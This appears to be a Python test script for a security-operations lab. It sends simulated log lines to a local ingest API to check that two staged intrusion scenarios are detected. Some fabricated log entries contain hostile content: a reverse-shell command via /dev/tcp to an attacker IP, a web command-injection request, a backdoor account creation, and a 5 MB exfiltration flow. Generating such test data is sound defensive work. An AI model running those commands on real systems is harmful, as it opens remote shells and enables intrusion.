import json
import os
import time
import httpx

API = os.getenv("SOC_URL", "http://localhost:8000")
ADMIN_H = {"X-API-Key": os.getenv("API_KEY", "change-me")}
INGEST_H = {"X-API-Key": os.getenv("INGEST_KEY", os.getenv("API_KEY", "change-me"))}


def send(host, source, lines):
    r = httpx.post(
        f"{API}/ingest",
        headers=INGEST_H,
        json={"host": host, "source": source, "lines": lines},
        timeout=15,
    )
    r.raise_for_status()
    print(f"[INGEST] {host}/{source} -> {r.json()}")
    time.sleep(0.5)


def main():
    # Reset lab if DRY_RUN=1
    rst = httpx.post(f"{API}/reset", headers=ADMIN_H, timeout=10)
    print(f"[RESET] status={rst.status_code}")

    # Scenario 1: Full APT Kill-Chain (Recon -> Brute Force -> PrivEsc -> Backdoor -> Audit Read -> Lateral -> C2 Exfil)
    att1 = "192.168.56.100"
    c2 = "203.0.113.55"
    ssh = lambda r, ip: f"host sshd[1]: {r} password for alice from {ip} port 5000 ssh2"
    send("victim1", "suricata", [json.dumps({"event_type": "alert", "src_ip": att1, "alert": {"signature": "ET SCAN Nmap"}})])
    send("victim1", "auth", [ssh("Failed", att1)] * 6)
    send("victim1", "auth", [ssh("Accepted", att1)])
    send(
        "victim1",
        "auth",
        [
            "host sudo: alice : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/bash",
            "host useradd[2]: new user: name=backdoor, UID=1002",
        ],
    )
    send(
        "victim1",
        "audit",
        [f'type=SYSCALL msg=audit({time.time() + 1:.3f}:1): success=yes AUID="alice" key="sensitive" name="/srv/secret/keys.pem"'],
    )
    send("victim2", "auth", [ssh("Accepted", "192.168.56.11")])
    send(
        "victim1",
        "suricata",
        [json.dumps({"event_type": "flow", "src_ip": "192.168.56.11", "dest_ip": c2, "flow": {"bytes_toserver": 5000000}})],
    )

    # Scenario 2: Web RCE + Reverse Shell + Persistence from a second IP targeting victim1 (triggers campaign correlation)
    att2 = "198.51.100.77"
    send("victim1", "web", [f'{att2} - - [15/Dec/2026:10:00:00 +0000] "GET /index.php?cmd=/bin/bash HTTP/1.1" 200'])
    send(
        "victim1",
        "audit",
        [
            f'type=EXECVE msg=audit({time.time() + 2:.3f}:3): argc=3 a0="bash" a1="-i" "/dev/tcp/{att2}/4444"',
            f'type=SYSCALL msg=audit({time.time() + 3:.3f}:4): success=yes AUID="www-data" key="persistence" name="/home/alice/.ssh/authorized_keys"',
        ],
    )

    time.sleep(1.5)
    incidents = httpx.get(f"{API}/incidents", headers=ADMIN_H, timeout=15).json()
    print(f"\n=== DETECTED INCIDENTS ({len(incidents)}) ===")
    for inc in incidents:
        print(
            f"- IP: {inc['ip']} | Score: {inc['score']:.0%} | Status: {inc['status']} | AI: {inc.get('ai')}\n"
            f"  Stages: {inc['stages']}\n"
            f"  IoCs: {inc.get('iocs')}\n"
            f"  TI: {inc.get('ti')}\n"
            f"  Related Campaign IPs: {inc.get('related_ips')}\n"
            f"  Auto Actions: {len(inc['actions'])} | Pending HITL: {inc.get('pending_approvals')}"
        )
    print("\nOpen Dashboard to inspect & approve HITL isolation: http://localhost:8501")


if __name__ == "__main__":
    main()
